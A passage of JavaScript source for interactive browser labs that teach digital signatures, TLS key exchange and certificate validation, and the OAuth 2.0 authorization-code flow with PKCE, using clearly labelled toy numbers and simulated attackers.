      var A = { n: 3233, e: 17, d: 2753 }, M = { n: 3127, e: 3, d: 2011 };   /* 61×53 and 53×59 */
      var h16 = function (s) { var h = 2166136261; for (var i = 0; i < s.length; i++) { h ^= s.charCodeAt(i); h = Math.imul(h, 16777619) >>> 0; } return h % 3000; };
      L.on(function () {
        g.innerHTML = '';
        var key = who.value === 'alice' ? A : M;
        var hs = h16(signed), sig = modpow(hs, key.d, key.n);
        var now = h16(msgIn.value), rec = modpow(sig, A.e, A.n), ok = rec === now;
        var box = function (x, y, w, title, lines, col) {
          K.R(x, y, w, 120, { f: col, fo: 0.1, s: col });
          K.T(x + 14, y + 26, title, { fs: 15, w: 800, c: col });
          lines.forEach(function (l, i) { K.T(x + 14, y + 54 + i * 24, l, { fs: 14, mono: 1 }); });
        };
        box(20, 20, 360, 'Signer', ['msg: "' + signed.slice(0, 24) + '"', 'hash = ' + hs, 'sig = hash^d mod n = ' + sig], who.value === 'alice' ? blue : red);
        box(420, 20, 360, 'Receiver', ['msg: "' + msgIn.value.slice(0, 24) + '"', 'hash(msg) = ' + now, 'sig^e mod n = ' + rec], ok ? green : red);
        K.Ln(380, 80, 420, 80, { s: MUTED, sw: 2 });
        K.R(20, 170, 760, 70, { f: ok ? green : red, fo: 0.14, s: ok ? green : red });
        K.T(400, 200, ok ? '✓ Valid: Alice signed exactly this message' : '✗ Invalid signature', { a: 'middle', fs: 18, w: 800, c: ok ? green : red });
        K.T(400, 226, ok ? 'integrity + authenticity proven' : msgIn.value !== signed ? 'the message changed after signing' : 'not made with Alice\'s private key', { a: 'middle', fs: 14, c: MUTED });
        K.T(20, 278, "Alice's public key (e, n) = (17, 3233) — from her certificate, signed by a CA you trust.", { fs: 14, c: MUTED });
        K.T(20, 300, 'Toy numbers; real signatures use SHA-256 and 2048-bit keys or elliptic curves.', { fs: 14, c: MUTED });
        oH.set(now); oS.set(sig); oV.set(ok ? 'valid' : 'invalid', ok ? 'good' : 'bad');
        L.say(ok ? 'The receiver recomputed the hash and undid the signature with the <b>public</b> key — they match. Now change one letter of the message.'
          : msgIn.value !== signed ? 'One changed character changes the hash, so the old signature <b>no longer fits</b>. Tampering is detected.'
            : 'Mallory can sign anything, but only with <b>her</b> key — Alice\'s public key rejects it. That is why certificates bind keys to names.');
      });
    }
  };

  /* ======================= TLS: key exchange, certificate checks, round trips ======================= */
  LABS['tls-handshake'] = {
    title: 'Agree a secret key, check the certificate, count the round trips',
    goal: 'Key exchange: pick both secrets and see that only the two ends can compute the key. Certificate: break the chain on purpose. Round trips: compare TLS 1.2, 1.3 and resumption.',
    h: 340,
    build: function (L) {
      var K = kit(L), g = K.G(); K.p = g;
      var col = { blue: L.color('blue'), amber: L.color('amber'), purple: L.color('purple'), green: L.color('green'), red: L.color('red'), teal: L.color('teal') };
      var last = function () { return L.panel.lastElementChild; };
      var mode = L.select({ label: 'Part', options: [['dh', 'Key exchange'], ['cert', 'Certificate'], ['rtt', 'Round trips']], value: 'dh' });
      var sa = L.slider({ label: 'Browser secret a', min: 2, max: 21, value: 6 }), eA = last();
      var sb = L.slider({ label: 'Server secret b', min: 2, max: 21, value: 15 }), eB = last();
      var host = L.select({ label: 'You typed', options: [['example.com', 'example.com'], ['www.example.com', 'www.'], ['shop.example.com', 'shop.'], ['examp1e.com', 'examp1e.com']], value: 'example.com' }), eH = last();
      var month = L.slider({ label: 'Today (months after issue)', min: 0, max: 18, value: 4, fmt: function (v) { return v + ' mo'; } }), eM = last();
      var inter = L.check({ label: 'Server sends the intermediate cert', value: true }), eI = last();
      var trust = L.check({ label: 'Root CA is in my trust store', value: true }), eT = last();
      var ver = L.select({ label: 'Protocol', options: [['12', 'TLS 1.2'], ['13', 'TLS 1.3'], ['0rtt', '1.3 resumed (0-RTT)']], value: '13' }), eV = last();
      var rtt = L.slider({ label: 'Round-trip time', min: 10, max: 300, step: 10, value: 100, fmt: function (v) { return v + ' ms'; } }), eR = last();
      var o1 = L.out('–'), o2 = L.out('–'), o3 = L.out('–');
      var lbl = function (o, t) { o.el.querySelector('small').textContent = t; };
      var P = 23, G = 5;
      var pw = function (b, e) { var r = 1; for (var i = 0; i < e; i++) r = r * b % P; return r; };
      var SAN = ['example.com', 'www.example.com'];
      L.on(function () {
        g.innerHTML = '';
        var m = mode.value;
        [[eA, 'dh'], [eB, 'dh'], [eH, 'cert'], [eM, 'cert'], [eI, 'cert'], [eT, 'cert'], [eV, 'rtt'], [eR, 'rtt']].forEach(function (x) { x[0].style.display = x[1] === m ? '' : 'none'; });
        if (m === 'dh') {
          var a = sa.value, b = sb.value, A = pw(G, a), B = pw(G, b), k1 = pw(B, a), k2 = pw(A, b);
          /* an eavesdropper sees p, g, A, B and must find a with g^a = A: try every exponent */
          var tries = 0; for (var x = 1; x < P; x++) { tries++; if (pw(G, x) === A) break; }
          K.R(20, 20, 230, 190, { f: col.blue, fo: 0.08, s: col.blue }); K.T(135, 46, 'Browser', { a: 'middle', fs: 16, w: 800, c: col.blue });
          K.R(550, 20, 230, 190, { f: col.green, fo: 0.08, s: col.green }); K.T(665, 46, 'Server', { a: 'middle', fs: 16, w: 800, c: col.green });
          K.T(36, 78, 'secret a = ' + a, { fs: 15, mono: 1, w: 700, c: col.red });
          K.T(36, 108, 'A = 5^' + a + ' mod 23 = ' + A, { fs: 14, mono: 1 });
          K.T(36, 168, 'key = B^a mod 23', { fs: 14, mono: 1 });
          K.T(36, 194, '    = ' + k1, { fs: 16, mono: 1, w: 800, c: col.purple });
          K.T(566, 78, 'secret b = ' + b, { fs: 15, mono: 1, w: 700, c: col.red });
          K.T(566, 108, 'B = 5^' + b + ' mod 23 = ' + B, { fs: 14, mono: 1 });
          K.T(566, 168, 'key = A^b mod 23', { fs: 14, mono: 1 });
          K.T(566, 194, '    = ' + k2, { fs: 16, mono: 1, w: 800, c: col.purple });
          K.Ln(250, 90, 550, 90, { s: col.blue, sw: 2.5 }); K.T(400, 82, 'A = ' + A + ' →', { a: 'middle', fs: 15, w: 700, c: col.blue });
          K.Ln(250, 130, 550, 130, { s: col.green, sw: 2.5 }); K.T(400, 122, '← B = ' + B, { a: 'middle', fs: 15, w: 700, c: col.green });
          K.R(270, 150, 260, 60, { f: col.amber, fo: 0.1, s: col.amber });
          K.T(400, 174, 'Eavesdropper sees 5, 23, ' + A + ', ' + B, { a: 'middle', fs: 14, w: 700 });
          K.T(400, 197, 'brute force: ' + tries + ' tries to find a', { a: 'middle', fs: 14, c: col.amber });
          K.T(400, 250, 'Toy numbers (p = 23). Real TLS uses X25519: about 2^128 work to break,', { a: 'middle', fs: 14, c: 'var(--muted)' });
          K.T(400, 272, 'and fresh secrets every handshake, so old traffic stays safe (forward secrecy).', { a: 'middle', fs: 14, c: 'var(--muted)' });
          lbl(o1, 'Browser key'); lbl(o2, 'Server key'); lbl(o3, 'Attacker tries');
          o1.set(k1, k1 === k2 ? 'good' : 'bad'); o2.set(k2, k1 === k2 ? 'good' : 'bad'); o3.set(tries + ' / 22', 'warn');
          L.say('Both ends get <b>' + k1 + '</b> — (5^' + b + ')^' + a + ' = (5^' + a + ')^' + b + ' — yet <b>' + k1 + '</b> never crossed the wire. Only A and B did.');
        } else if (m === 'cert') {
          var h = host.value, nameOk = SAN.indexOf(h) !== -1, dateOk = month.value <= 13, chainOk = inter.value, rootOk = trust.value;
          var CH = [['Example Root CA', 'self-signed · trust store', rootOk], ['Example Intermediate CA', 'signed by the root', chainOk], ['example.com', 'for example.com + www.', nameOk && dateOk]];
          CH.forEach(function (c, i) {
            var x = 30 + i * 260, ok = c[2], missing = i === 1 && !chainOk;
            K.R(x, 30, 220, 74, { f: missing ? 'var(--surface)' : ok ? col.green : col.red, fo: missing ? 1 : 0.1, s: missing ? 'var(--line-strong)' : ok ? col.green : col.red, sw: 2 });
            if (missing) L.svg('rect', { x: x, y: 30, width: 220, height: 74, rx: 8, style: 'fill:none;stroke:' + col.red + ';stroke-width:2;stroke-dasharray:6 5' }, g);
            K.T(x + 110, 60, c[0], { a: 'middle', fs: 15, w: 800, c: missing ? 'var(--muted)' : 'var(--text)' });
            K.T(x + 110, 84, missing ? 'not sent by server' : c[1], { a: 'middle', fs: 14, c: 'var(--muted)' });
            if (i < 2) K.T(x + 240, 72, '→', { a: 'middle', fs: 20, w: 800, c: 'var(--muted)' });
          });
          var checks = [['Chain reaches a trusted root', rootOk && chainOk, !chainOk ? 'intermediate missing' : 'unknown root'],
            ['Valid today (issued for ~13 months)', dateOk, 'expired ' + (month.value - 13) + ' mo ago'],
            ['Name matches “' + h + '”', nameOk, 'not in the SAN list'],
            ['Server proves it holds the private key', true, '']];
          checks.forEach(function (c, i) {
            var y = 140 + i * 38;
            K.C(42, y - 5, 11, { f: c[1] ? col.green : col.red });
            K.T(42, y, c[1] ? '✓' : '✗', { a: 'middle', fs: 14, w: 800, c: 'var(--surface)' });
            K.T(64, y, c[0], { fs: 15, w: 700 });
            if (!c[1]) K.T(500, y, c[2], { fs: 14, w: 700, c: col.red });
          });
          var all = checks.every(function (c) { return c[1]; }), fail = checks.filter(function (c) { return !c[1]; }).length;
          K.T(400, 318, all ? '🔒 connection is secure' : '⚠ Your connection is not private', { a: 'middle', fs: 16, w: 800, c: all ? col.green : col.red });
          lbl(o1, 'Checks passed'); lbl(o2, 'Browser'); lbl(o3, 'Cert age');
          o1.set((4 - fail) + ' / 4', all ? 'good' : 'bad'); o2.set(all ? 'padlock' : 'warning', all ? 'good' : 'bad'); o3.set(month.value + ' mo', dateOk ? '' : 'bad');
          L.say(all ? 'Every link verifies up to a root you already trust, and the name matches — only now is the key exchange worth anything.'
            : !nameOk ? 'A perfectly valid certificate <b>for a different name</b> is still rejected — that is what stops a look-alike site like examp1e.com.'
            : !dateOk ? 'Expired: the browser no longer trusts the certificate, even though the key itself still works.'
            : !chainOk ? 'Without the intermediate the browser cannot link example.com to the root. Servers must send the full chain.'
            : 'A root you do not trust means anyone could have made this chain — exactly what a man-in-the-middle would present.');
        } else {
          var R = rtt.value, v = ver.value, tls = v === '12' ? 2 : v === '13' ? 1 : 0;
          var rows = [['TCP handshake', 1, col.purple], ['TLS handshake', tls, col.amber], ['HTTP request → first byte', v === '0rtt' ? 0 : 1, col.blue]];
          if (v === '0rtt') rows[2] = ['request sent with early data', 1, col.blue];
          var total = rows.reduce(function (s, r) { return s + r[1]; }, 0), x0 = 260, W = 460, mx = 4;
          rows.forEach(function (r, i) {
            var y = 40 + i * 60, x = x0 + rows.slice(0, i).reduce(function (s, q) { return s + q[1]; }, 0) / mx * W;
            K.T(x0 - 14, y + 22, r[0], { a: 'end', fs: 14, w: 700 });
            if (r[1]) { K.R(x, y, r[1] / mx * W, 32, { f: r[2], s: 'none', fo: 0.85, rx: 4 }); K.T(x + r[1] / mx * W / 2, y + 22, r[1] + ' RTT', { a: 'middle', fs: 14, w: 800, c: 'var(--surface)' }); }
            else K.T(x + 6, y + 22, 'skipped', { fs: 14, c: 'var(--muted)' });
          });
          for (var t = 0; t <= mx; t++) { K.Ln(x0 + t / mx * W, 216, x0 + t / mx * W, 224, {}); K.T(x0 + t / mx * W, 244, t * R + ' ms', { a: 'middle', fs: 14, c: 'var(--muted)' }); }
          K.Ln(x0, 220, x0 + W, 220, {});
          K.T(400, 290, 'Time to first byte: ' + total + ' round trips × ' + R + ' ms = ' + total * R + ' ms', { a: 'middle', fs: 16, w: 800 });
          lbl(o1, 'Round trips'); lbl(o2, 'First byte'); lbl(o3, 'Saved vs TLS 1.2');
          o1.set(total, total <= 2 ? 'good' : 'warn'); o2.set(total * R + ' ms'); o3.set((4 - total) * R + ' ms', total < 4 ? 'good' : '');
          L.say(v === '12' ? 'TLS 1.2 needs <b>two</b> round trips before any data — painful on a ' + R + ' ms mobile link.'
            : v === '13' ? 'TLS 1.3 sends its key share in the very first message, so the handshake is <b>one</b> round trip.'
            : '0-RTT resumption sends the request with the first flight. Fast — but early data can be <b>replayed</b>, so only use it for safe, idempotent requests.');
        }
      });
    }
  };

  /* ======================= OAuth 2.0 + OIDC with PKCE ======================= */
  LABS['oauth-oidc'] = {
    title: 'Run the authorization-code flow with PKCE',
    goal: 'Choose the scopes, then let the real app — or an attacker who stole the code — redeem it. PKCE hashes are computed live with SHA-256. Then call the API.',
    h: 360,
    build: function (L) {
      var K = kit(L), g = K.G(); K.p = g;
      var col = { blue: L.color('blue'), amber: L.color('amber'), purple: L.color('purple'), green: L.color('green'), red: L.color('red'), teal: L.color('teal') };
      var who = L.select({ label: 'Who redeems the code', options: [['app', 'The app'], ['atk', 'Attacker']], value: 'app' });
      var pkce = L.check({ label: 'Use PKCE', value: true });
      var sProf = L.check({ label: 'scope: profile', value: true });
      var sRead = L.check({ label: 'scope: orders:read', value: true });
      var sWrite = L.check({ label: 'scope: orders:write', value: false });
      var call = L.select({ label: 'API call', options: [['me', 'GET /userinfo'], ['read', 'GET /orders'], ['write', 'POST /orders']], value: 'read' });
      var mins = L.slider({ label: 'Minutes since login', min: 0, max: 30, value: 2, fmt: function (v) { return v + ' min'; } });
      L.button('New login (new verifier)', function () { fresh(); });
      var oX = L.out('Token request'), oA = L.out('API answer'), oS = L.out('Scopes granted');
      var st = { verifier: '', challenge: '', atkHash: '', ready: false };
      var b64u = function (buf) { var s = ''; new Uint8Array(buf).forEach(function (b) { s += String.fromCharCode(b); }); return btoa(s).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, ''); };
      var rnd = function (n) { var a = new Uint8Array(n); crypto.getRandomValues(a); return b64u(a.buffer); };
      var sha = function (s) { return crypto.subtle.digest('SHA-256', new TextEncoder().encode(s)).then(b64u); };
      function fresh() {
        st.ready = false; st.verifier = rnd(32); var guess = rnd(32);
        Promise.all([sha(st.verifier), sha(guess)]).then(function (h) { st.challenge = h[0]; st.atkHash = h[1]; st.ready = true; L.update(); });
        L.update();
      }
      var LANE = [['Browser', 90], ['App', 290], ['Auth server', 510], ['API', 710]];
      L.on(function () {
        g.innerHTML = '';
        var atk = who.value === 'atk', usePk = pkce.value;
        var scopes = ['openid'].concat(sProf.value ? ['profile'] : [], sRead.value ? ['orders:read'] : [], sWrite.value ? ['orders:write'] : []);
        /* server-side check of the token request */
        var sentHash = atk ? st.atkHash : st.challenge;
        var pkOk = !usePk || (st.ready && sentHash === st.challenge);
        var issued = st.ready && pkOk, toAtk = issued && atk;
        var need = { me: 'profile', read: 'orders:read', write: 'orders:write' }[call.value];
        var expired = mins.value > 10, scopeOk = scopes.indexOf(need) !== -1;
        var api = !issued ? null : expired ? [401, 'invalid_token (expired)'] : !scopeOk ? [403, 'insufficient_scope'] : [200, 'OK'];
        LANE.forEach(function (l, i) {
          K.R(l[1] - 70, 12, 140, 34, { f: i === 2 ? col.purple : col.blue, fo: 0.12, s: i === 2 ? col.purple : col.blue });
          K.T(l[1], 35, l[0], { a: 'middle', fs: 15, w: 800 });
          K.Ln(l[1], 46, l[1], 276, { s: 'var(--line)', sw: 2, d: '4 5' });
        });
        var rows = [
          [0, 2, 'redirect: scope, challenge', col.blue, true],
          [0, 2, 'user logs in + consents', col.purple, true],
          [2, 1, '?code=… (via browser)', col.amber, true],
          [atk ? -1 : 1, 2, 'code + ' + (usePk ? 'verifier' : 'no verifier'), atk ? col.red : col.blue, true],
          [2, atk ? -1 : 1, issued ? 'access + id token' : 'invalid_grant', issued ? (atk ? col.red : col.green) : col.red, issued],
          [atk ? -1 : 1, 3, issued ? 'Bearer token → ' + (api ? api[0] : '') : 'no token, no call', api && api[0] === 200 ? (atk ? col.red : col.green) : col.red, !!issued]
        ];
        rows.forEach(function (r, i) {
          var y = 80 + i * 37, x1 = r[0] < 0 ? 62 : LANE[r[0]][1], x2 = r[1] < 0 ? 62 : LANE[r[1]][1];
          if (i === 1) { K.R(LANE[2][1] - 100, y - 22, 200, 24, { f: col.purple, fo: 0.08, s: col.purple, rx: 12 }); K.T(LANE[2][1], y - 5, r[2], { a: 'middle', fs: 14, w: 700 }); return; }
          var dir = x2 > x1 ? 1 : -1;
          K.Ln(x1, y, x2 - dir * 6, y, { s: r[3], sw: 2.5, d: r[4] ? '' : '6 5' });
          K.P('M ' + (x2 - dir * 10) + ' ' + (y - 5) + ' L ' + x2 + ' ' + y + ' L ' + (x2 - dir * 10) + ' ' + (y + 5), { s: r[3], sw: 2.5 });
          var mid = (x1 + x2) / 2;
          var tw = r[2].length * 7.4 + 12;
          K.R(mid - tw / 2, y - 24, tw, 18, { f: 'var(--surface)', s: 'none', rx: 4, fo: 0.9 });
          K.T(mid, y - 10, r[2], { a: 'middle', fs: 14, w: 700, c: r[3] });
        });
        if (atk) { K.R(4, 178, 52, 96, { f: col.red, fo: 0.12, s: col.red }); K.T(30, 214, 'thief', { a: 'middle', fs: 14, w: 800, c: col.red }); K.T(30, 246, '☠', { a: 'middle', fs: 18, c: col.red }); }
        /* PKCE math, live */
        var sh = function (s) { return s ? s.slice(0, 22) + '…' : '…'; };
        K.T(24, 302, 'challenge (sent at step 1) = SHA256(verifier) = ' + (usePk ? sh(st.challenge) : '— (PKCE off)'), { fs: 14, mono: 1 });
        K.T(24, 325, 'server: SHA256(' + (atk ? 'attacker’s guess' : 'verifier') + ') = ' + (usePk ? sh(sentHash) : '— not checked'), { fs: 14, mono: 1, c: usePk ? (pkOk ? col.green : col.red) : 'var(--muted)' });
        K.T(24, 348, usePk ? (pkOk ? '✓ match — tokens issued' : '✗ mismatch — code is useless without the verifier') : '⚠ without PKCE, anyone holding the code can redeem it', { fs: 14, w: 800, c: usePk ? (pkOk ? col.green : col.red) : col.amber });
        oX.set(!st.ready ? '…' : issued ? (atk ? 'stolen!' : '200 tokens') : 'rejected', issued ? (atk ? 'bad' : 'good') : atk ? 'good' : 'bad');
        oA.set(api ? api[0] + '' : '–', api ? (api[0] === 200 ? (atk ? 'bad' : 'good') : 'warn') : '');
        oS.set(scopes.length + ' scopes', scopes.length > 3 ? 'warn' : '');
        L.say(toAtk ? '⚠ PKCE is off, so the <b>stolen code works</b>: the attacker now holds your tokens. Switch PKCE on.'
          : atk && usePk ? 'The attacker has the code but not the verifier — the server hashes their guess, it does not match the challenge: <b>invalid_grant</b>.'
          : expired ? 'Access tokens are short-lived (10 min here). After ' + mins.value + ' min the API says <b>401</b> — the app uses its refresh token for a new one.'
          : !scopeOk ? 'The token is valid but lacks <b>' + need + '</b>: the API answers <b>403 insufficient_scope</b>. Ask only for what you need — least privilege.'
          : call.value === 'me' ? 'OIDC adds the <b>id_token</b> and /userinfo: <i>who</i> logged in. OAuth alone only says what the app may <i>do</i>.'
          : 'The app called the API with a scoped bearer token — it never saw the password. Granted: ' + scopes.join(' '));
      });
      fresh();
    }
  };
})();
